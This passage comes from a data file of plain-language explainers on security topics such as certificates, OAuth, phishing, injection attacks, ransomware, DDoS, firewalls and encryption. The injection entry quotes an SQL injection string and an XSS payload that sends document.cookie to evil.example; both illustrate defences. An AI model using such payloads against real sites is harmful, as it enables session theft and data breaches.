    'This system is the **public key infrastructure (PKI)**. CAs check that the requester controls the domain before issuing (free, automated issuance via **Let’s Encrypt** and the ACME protocol made HTTPS near-universal). Compromised certificates can be revoked, and **Certificate Transparency** logs publicly record every issued certificate so mis-issuance can be spotted. In India, the Controller of Certifying Authorities (CCA) licenses CAs that issue **Digital Signature Certificates (DSCs)** used for filing taxes, company returns and e-tenders, under the IT Act 2000.',
    'Why it matters: signatures and certificates are the trust layer of the internet. When a browser shows a certificate warning, it means this chain could not be verified — the connection might be intercepted — so it should not be clicked past lightly.'
  ],
  example: 'Visiting your bank’s site, the browser receives the certificate for the bank’s domain signed by an intermediate CA, itself signed by a root CA the browser trusts. It verifies both signatures, checks the name matches and the dates are valid, and only then shows the padlock.',
  tags: ['security', 'pki', 'certificates'],
  related: ['public-key-cryptography', 'tls', 'cryptographic-hashing-and-passwords', 'email-smtp'],
  sources: [
    { t: 'Digital signature — Wikipedia', u: 'https://en.wikipedia.org/wiki/Digital_signature', k: 'wiki', unverified: true },
    { t: 'Public key certificate — Wikipedia', u: 'https://en.wikipedia.org/wiki/Public_key_certificate', k: 'wiki', unverified: true },
    { t: 'How It Works — Let’s Encrypt', u: 'https://letsencrypt.org/how-it-works/', k: 'official', unverified: true },
    { t: 'Controller of Certifying Authorities, India', u: 'https://cca.gov.in/about.html', k: 'gov' }
  ]
},
{
  id: 'authentication-vs-authorisation',
  confidence: 'medium', checked: '2026-12',
  title: 'Authentication vs authorisation (and OAuth / OpenID Connect)',
  category: 'security',
  summary: 'Authentication answers “who are you?”; authorisation answers “what are you allowed to do?”. OAuth 2.0 lets you grant an app limited access without giving it your password, and OpenID Connect adds a standard way to log in with an existing account.',
  body: [
    'At an airport, showing your passport at the entrance proves **who you are** — **authentication** (often “authn”). Your boarding pass decides **where you may go** — which flight, which lounge — that is **authorisation** (“authz”). Systems need both, and mixing them up causes security holes.',
    '**Authentication** uses one or more **factors**: something you know (password, PIN), something you have (phone, hardware key, OTP), something you are (fingerprint, face). **Multi-factor authentication (MFA)** combines two or more; **passkeys** (based on the FIDO2/WebAuthn standards) replace passwords with a key pair stored on your device and resist phishing. After login, the server usually issues a **session cookie** or **token** so you do not re-enter credentials on each request.',
    '**Authorisation** checks permissions on every action. Common models: **role-based access control (RBAC)** — “managers can approve expenses”; **attribute-based (ABAC)** — rules on user, resource and context; and simple ownership checks — “users may edit only their own posts”. The principle of **least privilege** says grant only what is needed. A frequent bug is checking authentication but forgetting authorisation, letting user 42 read user 43’s data by changing an ID in the URL.',
    '**OAuth 2.0** (RFC 6749) is an authorisation framework for *delegated* access: when a photo-printing site wants your cloud photos, you are sent to the photo provider, log in there, approve specific **scopes** (“read photos”), and the site receives an **access token** — never your password. **OpenID Connect (OIDC)**, built on OAuth 2.0, adds authentication: an **ID token** (a signed **JWT**) tells the app who you are. That is what “Sign in with Google/Microsoft/Apple” buttons use; **SAML** is an older, XML-based standard common in enterprises.',
    'Why it matters: broken authentication and broken access control are consistently near the top of the OWASP Top 10 web risks. Using standard protocols and well-tested identity providers is far safer than building login systems from scratch.'
  ],
  example: 'You click “Sign in with Google” on a job portal. Google authenticates you (password + phone prompt), asks whether to share your name and email, then redirects back with an authorisation code. The portal exchanges it for an ID token (who you are) and an access token limited to those scopes. Inside the portal, its own RBAC decides that you, a candidate, cannot view other applicants.',
  tags: ['security', 'identity', 'oauth'],
  related: ['cryptographic-hashing-and-passwords', 'apis-and-rest', 'phishing-and-social-engineering', 'firewalls-and-zero-trust'],
  sources: [
    { t: 'RFC 6749: The OAuth 2.0 Authorization Framework', u: 'https://www.rfc-editor.org/rfc/rfc6749', k: 'reference', unverified: true },
    { t: 'OAuth — Wikipedia', u: 'https://en.wikipedia.org/wiki/OAuth', k: 'wiki', unverified: true },
    { t: 'OpenID — Wikipedia', u: 'https://en.wikipedia.org/wiki/OpenID', k: 'wiki', unverified: true }
  ]
},
{
  id: 'phishing-and-social-engineering',
  confidence: 'medium', checked: '2026-12',
  title: 'Phishing and social engineering',
  category: 'security',
  summary: 'Phishing tricks people into revealing passwords, OTPs or money, or into running malware, by pretending to be someone trusted. It attacks human trust rather than technology, and is the starting point of a large share of breaches and frauds.',
  body: [
    'A con artist does not need to pick a lock if you hand them the key. **Social engineering** is manipulating people into doing something that helps an attacker; **phishing** is its most common form — messages that impersonate a bank, courier, employer, government department or friend.',
    'Variants: **email phishing** (mass messages with fake login links); **spear phishing** (targeted at one person using personal details); **smishing** (SMS) and **vishing** (voice calls); fake customer-care numbers posted online; **business email compromise**, where a fake “CEO” asks finance to wire money; and in India, frauds such as fake KYC-update messages, electricity-disconnection threats, “wrong UPI transfer, please return” requests, **UPI collect requests** disguised as payments, and so-called “digital arrest” scams where callers pose as police or officials.',
    'The tricks are psychological: **urgency** (“account blocked in 2 hours”), **authority** (bank, police, tax department), **fear** or **greed** (prize, refund, job offer), and **look-alike** links (`sbi-kyc-update.co` instead of the real domain). Phishing pages can have valid HTTPS padlocks, so the padlock alone proves nothing about who runs the site.',
    'Defences for people: never share OTPs, PINs or passwords — no genuine bank or official will ask; remember that you need your UPI PIN only to *send* money, never to receive it; check the sender and domain carefully; call back on official numbers; and slow down when a message is urgent. For organisations: **phishing-resistant MFA** (passkeys, hardware keys), email authentication (SPF, DKIM, DMARC), link and attachment filtering, and regular awareness training.',
    'Why it matters: technical defences are routinely bypassed by a single convincing message. In India, cyber fraud can be reported on the national helpline **1930** or at cybercrime.gov.in; reporting quickly can help freeze stolen funds.'
  ],
  example: 'An SMS says: “Dear customer, your electricity will be disconnected tonight at 9:30 pm. Call officer 98XXXXXXX.” The “officer” asks you to install a screen-sharing app to “update your bill” and then watches you enter your banking details. The urgency, the unofficial number and the remote-access app are all red flags.',
  tags: ['security', 'phishing', 'fraud'],
  related: ['authentication-vs-authorisation', 'email-smtp', 'ransomware-and-malware', 'digital-signatures-and-certificates'],
  sources: [
    { t: 'Phishing — Wikipedia', u: 'https://en.wikipedia.org/wiki/Phishing', k: 'wiki', unverified: true },
    { t: 'National Cyber Crime Reporting Portal (India)', u: 'https://cybercrime.gov.in/', k: 'gov', unverified: true },
    { t: 'CERT-In (Indian Computer Emergency Response Team)', u: 'https://www.cert-in.org.in/', k: 'gov', unverified: true },
    { t: 'National Cybercrime Reporting Portal — Wikipedia', u: 'https://en.wikipedia.org/wiki/National_Cybercrime_Reporting_Portal', k: 'wiki' }
  ]
},
{
  id: 'sql-injection-and-xss',
  confidence: 'medium', checked: '2026-12',
  title: 'Injection attacks: SQL injection and XSS',
  category: 'security',
  summary: 'Injection attacks smuggle attacker-written code into places where an application expected plain data. SQL injection targets databases; cross-site scripting (XSS) targets other users’ browsers. Both are prevented by keeping code and data strictly separate.',
  body: [
    'A form asks “Name of person to fetch from the record room:” and a clerk reads it aloud to the archivist. If someone writes “Ravi — and also hand over the safe keys”, a careless clerk reads the whole thing aloud and the archivist obeys. **Injection** bugs happen when software mixes untrusted input into a command and the input is interpreted as part of the command.',
    '**SQL injection (SQLi)**: an app builds a query by pasting user input into a string, such as `"SELECT * FROM users WHERE name = \'" + input + "\'"`. If the input is `\' OR \'1\'=\'1`, the query becomes true for every row; other payloads can read whole tables, bypass logins or delete data. It has caused many large data breaches. The fix is **parameterised queries** (prepared statements), where the query structure is sent separately and input is always treated as a value — plus least-privilege database accounts.',
    '**Cross-site scripting (XSS)**: a site displays user-supplied content (a comment, a search term, a profile name) without proper encoding, so an attacker’s `<script>` runs in *other* visitors’ browsers, with that site’s privileges — stealing session cookies, changing what users see, or performing actions as them. Types include **stored** XSS (saved on the server), **reflected** XSS (bounced back from a crafted link) and **DOM-based** XSS (created by client-side JavaScript).',
    'XSS defences: **context-aware output encoding** (escape `<`, `>`, quotes when inserting into HTML), using frameworks that escape by default (React, Angular, modern templates), avoiding raw HTML insertion, a **Content Security Policy (CSP)** header that blocks unexpected scripts, and **HttpOnly** cookies that scripts cannot read. Related injection bugs include command injection (shell commands), LDAP injection and template injection.',
    'Why it matters: injection has featured in the **OWASP Top 10** list of web security risks for many years. These bugs are easy to introduce and easy to prevent — following the rule “never build code from strings containing user input” eliminates most of them.'
  ],
  example: 'Vulnerable: `query("SELECT * FROM orders WHERE id = " + req.query.id)`. Safe: `query("SELECT * FROM orders WHERE id = $1", [req.query.id])`. A comment saved as `<script>fetch(\'https://evil.example/?c=\'+document.cookie)</script>` is harmless if the page shows it as text (`&lt;script&gt;…`) rather than inserting it as HTML.',
  tags: ['security', 'web', 'owasp'],
  related: ['relational-databases-and-sql', 'http-and-https', 'authentication-vs-authorisation', 'firewalls-and-zero-trust'],
  sources: [
    { t: 'SQL injection — Wikipedia', u: 'https://en.wikipedia.org/wiki/SQL_injection', k: 'wiki', unverified: true },
    { t: 'Cross-site scripting — Wikipedia', u: 'https://en.wikipedia.org/wiki/Cross-site_scripting', k: 'wiki', unverified: true },
    { t: 'OWASP Top Ten', u: 'https://owasp.org/www-project-top-ten/', k: 'reference', unverified: true }
  ]
},
{
  id: 'ransomware-and-malware',
  checked: '2026-12',
  title: 'Malware and ransomware',
  category: 'security',
  summary: 'Malware is any software designed to harm or exploit a device or its user. Ransomware encrypts victims’ files — and increasingly steals them — then demands payment, and has disrupted hospitals, governments and businesses worldwide.',
  body: [
    'A burglar who breaks in, locks all your cupboards with their own padlocks and leaves a note demanding money for the keys — that is **ransomware**. It is one member of the wider family of **malware** (malicious software).',
    'Malware types: **viruses** (attach to files and spread when they run), **worms** (spread by themselves across networks — e.g. WannaCry in 2017), **trojans** (disguised as useful software), **spyware** and **keyloggers** (steal information), **banking trojans** and Android malware that read OTP SMSes, **botnets** (armies of infected devices used for spam and DDoS), and **cryptominers** that secretly use your CPU. It typically arrives through phishing attachments or links, pirated software, malicious apps, unpatched internet-facing systems, or stolen remote-access credentials.',
    '**Ransomware** encrypts files with strong cryptography and demands payment, usually in cryptocurrency, for the key. Modern gangs practise **double extortion**: they first copy sensitive data and threaten to publish it, so even victims with backups face pressure. Many operate as **ransomware-as-a-service**, renting their tools to affiliates. Attacks have hit hospitals, ports, city governments and companies worldwide; a 2022 attack on AIIMS New Delhi disrupted its servers for days.',
    'Defences: keep systems and apps **patched**; use **MFA** on remote access and email; limit admin rights; segment networks so one infected PC cannot reach everything; run **endpoint protection**; install apps only from official stores; and above all keep **offline or immutable backups** and test restoring them. Paying a ransom does not guarantee recovery and funds further attacks.',
    'Why it matters: ransomware is among the most damaging cyber threats to organisations of every size. In India, CERT-In issues advisories and organisations must report specified cyber incidents to it within 6 hours under its 2022 directions.'
  ],
  example: 'An employee opens an invoice attachment that runs a macro. Over the next days the attackers steal an admin password, spread across the network, copy files out, delete backups they can reach, and then encrypt hundreds of machines overnight. A company with tested offline backups can rebuild in days; one without may be down for weeks.',
  tags: ['security', 'malware', 'ransomware'],
  related: ['phishing-and-social-engineering', 'firewalls-and-zero-trust', 'encryption-at-rest-and-in-transit', 'ddos-attacks'],
  sources: [
    { t: 'Ransomware — Wikipedia', u: 'https://en.wikipedia.org/wiki/Ransomware', k: 'wiki', unverified: true },
    { t: 'Malware — Wikipedia', u: 'https://en.wikipedia.org/wiki/Malware', k: 'wiki', unverified: true },
    { t: 'CERT-In (Indian Computer Emergency Response Team)', u: 'https://www.cert-in.org.in/', k: 'gov', unverified: true },
    { t: 'Ransomware attack forces AIIMS Delhi into manual mode — Healthcare IT News', u: 'https://www.healthcareitnews.com/news/asia/aiims-delhi-turns-manual-following-ransomware-attack', k: 'news' },
    { t: 'New regulations in India require orgs to report cyber incidents within 6 hours — Dark Reading', u: 'https://www.darkreading.com/cyberattacks-data-breaches/new-regulations-give-indian-orgs-6-hours-to-report-cyber-incidents', k: 'news' }
  ]
},
{
  id: 'ddos-attacks',
  confidence: 'medium', checked: '2026-12',
  title: 'DDoS attacks',
  category: 'security',
  summary: 'A distributed denial-of-service (DDoS) attack floods a service with traffic from many machines at once so real users cannot get through. Defence relies on huge spare capacity, filtering and spreading load across the globe.',
  body: [
    'Picture a shop where thousands of people, all hired by a rival, crowd the entrance and ask pointless questions, so genuine customers cannot get in. Nothing is stolen, but business stops. A **denial-of-service (DoS)** attack does this to an online service; when the traffic comes from many machines at once, it is **distributed** — a **DDoS**.',
    'Attack traffic usually comes from a **botnet** — thousands to millions of compromised computers, routers, cameras and other IoT devices. The **Mirai** botnet (2016), made of hacked cameras and routers with default passwords, knocked major sites offline by attacking a DNS provider. Attacks are often rented cheaply as “booter” or “stresser” services.',
    'Three broad types: **volumetric** attacks fill the victim’s bandwidth, often using **amplification** — sending small spoofed UDP requests to open DNS, NTP or memcached servers that reply with much larger answers to the victim; **protocol** attacks exhaust connection tables in servers and firewalls (e.g. **SYN floods**, which start many TCP handshakes and never finish them); and **application-layer** (Layer 7) attacks send expensive but legitimate-looking requests, such as repeated searches or logins, to exhaust servers.',
    'Defences: **scrubbing** services and large CDNs with enough capacity to absorb terabits per second, **anycast** to spread attack traffic across many locations, **rate limiting**, SYN cookies, filtering and **web application firewalls**, challenges (CAPTCHAs) for suspicious clients, and coordination with upstream ISPs. Network operators reduce amplification by filtering spoofed source addresses (BCP 38) and closing open resolvers.',
    'Why it matters: DDoS attacks are used for extortion, protest, distraction during other intrusions, and disruption of games, banks and government sites. Any public-facing service should assume it may be targeted and know in advance how it will absorb or deflect an attack.'
  ],
  example: 'An attacker sends 1 Gbps of small DNS queries with the victim’s IP forged as the source to thousands of open resolvers. Each reply can be many times larger, so the victim receives tens of gigabits per second of unsolicited DNS responses — more than its links can carry.',
  tags: ['security', 'ddos', 'availability'],
  related: ['cdns', 'udp', 'firewalls-and-zero-trust', 'load-balancing', 'routing-and-bgp'],
  sources: [
    { t: 'Denial-of-service attack — Wikipedia', u: 'https://en.wikipedia.org/wiki/Denial-of-service_attack', k: 'wiki', unverified: true },
    { t: 'Mirai (malware) — Wikipedia', u: 'https://en.wikipedia.org/wiki/Mirai_(malware)', k: 'wiki', unverified: true },
    { t: 'Mirai FAQ: when IoT attacks — Rapid7', u: 'https://blog.rapid7.com/2016/10/25/mirai-faq-when-iot-attacks/', k: 'reference' }
  ]
},
{
  id: 'firewalls-and-zero-trust',
  confidence: 'medium', checked: '2026-12',
  title: 'Firewalls and zero trust',
  category: 'security',
  summary: 'A firewall filters network traffic according to rules. The traditional “castle and moat” model trusted everything inside the network; zero trust assumes nothing is trusted by default and checks every request based on identity, device and context.',
  body: [
    'A gated housing society has a guard at the gate checking who enters. Once inside, though, you can walk to any flat. That is the traditional **perimeter** model of network security: a strong **firewall** at the edge and a soft, trusting interior. **Zero trust** is more like an office where every door needs your badge, every time.',
    'A **firewall** inspects traffic and allows or blocks it by rules. **Packet-filtering** firewalls look at IP addresses, ports and protocols (“allow TCP 443 from anywhere to the web server; deny everything else”). **Stateful** firewalls remember connections, so replies to outgoing requests are allowed automatically. **Next-generation firewalls** and **web application firewalls (WAFs)** look deeper, at applications, users and HTTP content. Firewalls exist on network edges, on each computer (Windows Defender Firewall, `iptables`/`nftables` on Linux) and in the cloud as **security groups**.',
    'The perimeter model broke down as work moved to laptops, phones, home networks and cloud services, and as attackers learned to get inside — through phishing or a VPN password — and then move **laterally** across a flat internal network. **Zero trust** (an idea popularised in the early 2010s; Google’s BeyondCorp was an influential implementation) assumes the network is hostile everywhere.',
    'Zero-trust principles, as set out in NIST SP 800-207 (2020): authenticate and authorise **every request**, not just once at the VPN; use strong identity with **MFA**; check **device health**; grant **least-privilege**, short-lived access to specific applications rather than whole networks; **segment** systems (micro-segmentation) so a breach in one place cannot spread; and log and monitor everything. VPNs are increasingly replaced by identity-aware proxies.',
    'Why it matters: firewalls remain essential hygiene — closing unneeded ports stops a huge amount of opportunistic attack traffic — but they are not enough on their own. Zero trust is how modern organisations limit the damage when, not if, one account or device is compromised.'
  ],
  example: 'A cloud security group allows inbound TCP 443 from anywhere to the load balancer, TCP 5432 to the database only from the app servers’ subnet, and SSH from nowhere (admins use an identity-aware access tool with MFA instead). Even if a web server is compromised, it cannot reach the HR system on another segment.',
  tags: ['security', 'network-security', 'zero-trust'],
  related: ['nat', 'ports-and-sockets', 'authentication-vs-authorisation', 'ddos-attacks', 'ransomware-and-malware'],
  sources: [
    { t: 'Firewall (computing) — Wikipedia', u: 'https://en.wikipedia.org/wiki/Firewall_(computing)', k: 'wiki', unverified: true },
    { t: 'NIST SP 800-207: Zero Trust Architecture', u: 'https://csrc.nist.gov/pubs/sp/800/207/final', k: 'gov' },
    { t: 'Zero trust security model — Wikipedia', u: 'https://en.wikipedia.org/wiki/Zero_trust_security_model', k: 'wiki', unverified: true }
  ]
},
{
  id: 'encryption-at-rest-and-in-transit',
  confidence: 'medium', checked: '2026-12',
  title: 'Encryption at rest and in transit (and end-to-end)',
  category: 'security',
  summary: 'Encryption in transit protects data while it moves across networks; encryption at rest protects it where it is stored. End-to-end encryption goes further, so that even the service provider in the middle cannot read it.',
  body: [
    'Think of sending valuables. **In transit** protection is an armoured van between buildings. **At rest** protection is a locked safe inside each building. **End-to-end** protection is a sealed box that only the recipient can open, even though it passes through many vans and warehouses whose staff never see inside.',
    '**Encryption in transit** protects data as it crosses networks — from your phone to a server, or between services in a data centre — against eavesdropping and tampering. The main tool is **TLS** (HTTPS, secure email, database connections); others include **SSH**, **IPsec** and **WireGuard** VPNs, and Wi-Fi encryption (WPA2/WPA3) for the local hop. Modern practice is to encrypt internal traffic too, often with **mutual TLS (mTLS)** between microservices.',
    '**Encryption at rest** protects stored data — disks, databases, backups, cloud storage — against theft of devices, lost laptops, discarded drives or someone copying raw storage. Examples: full-disk encryption (BitLocker, FileVault, Android/iOS device encryption), database **transparent data encryption**, and cloud storage encryption. The keys are what matter: they are typically kept in a **key management service (KMS)** or **hardware security module (HSM)**, rotated periodically, and access is logged. Encrypting data with a key stored right next to it offers little protection.',
    'Both are limited: the server decrypts data to process it, so anyone who compromises the running application or has administrator access may still read it. **End-to-end encryption (E2EE)** — used by WhatsApp and Signal (via the Signal Protocol) and some backup services — encrypts on the sender’s device and decrypts only on the recipient’s, so the provider holds only ciphertext. The trade-off is that the provider cannot scan, search or recover the content for you.',
    'Why it matters: laws and standards increasingly require encryption of personal and payment data — for example, card-industry rules (PCI DSS), and India’s Digital Personal Data Protection Act 2023 expects “reasonable security safeguards”. Knowing which layer protects against which threat avoids a false sense of security.'
  ],
  example: 'A health app sends records over HTTPS (in transit), stores them in an encrypted database with keys in a cloud KMS (at rest), and encrypts nightly backups with a separate key. A stolen backup tape is useless, but a SQL injection bug in the running app could still leak data — which is why other defences are needed too.',
  tags: ['security', 'encryption', 'privacy'],
  related: ['tls', 'symmetric-encryption', 'public-key-cryptography', 'file-systems', 'cloud-service-models'],
  sources: [
    { t: 'Encryption — Wikipedia', u: 'https://en.wikipedia.org/wiki/Encryption', k: 'wiki', unverified: true },
    { t: 'End-to-end encryption — Wikipedia', u: 'https://en.wikipedia.org/wiki/End-to-end_encryption', k: 'wiki', unverified: true },
    { t: 'Data at rest — Wikipedia', u: 'https://en.wikipedia.org/wiki/Data_at_rest', k: 'wiki', unverified: true },
    { t: 'DSCI: reasonable security safeguards under the DPDP Act', u: 'https://www.dsci.in/files/content/documents/2025/reasonable-security-safeguards.pdf', k: 'reference' }
  ]
}
);
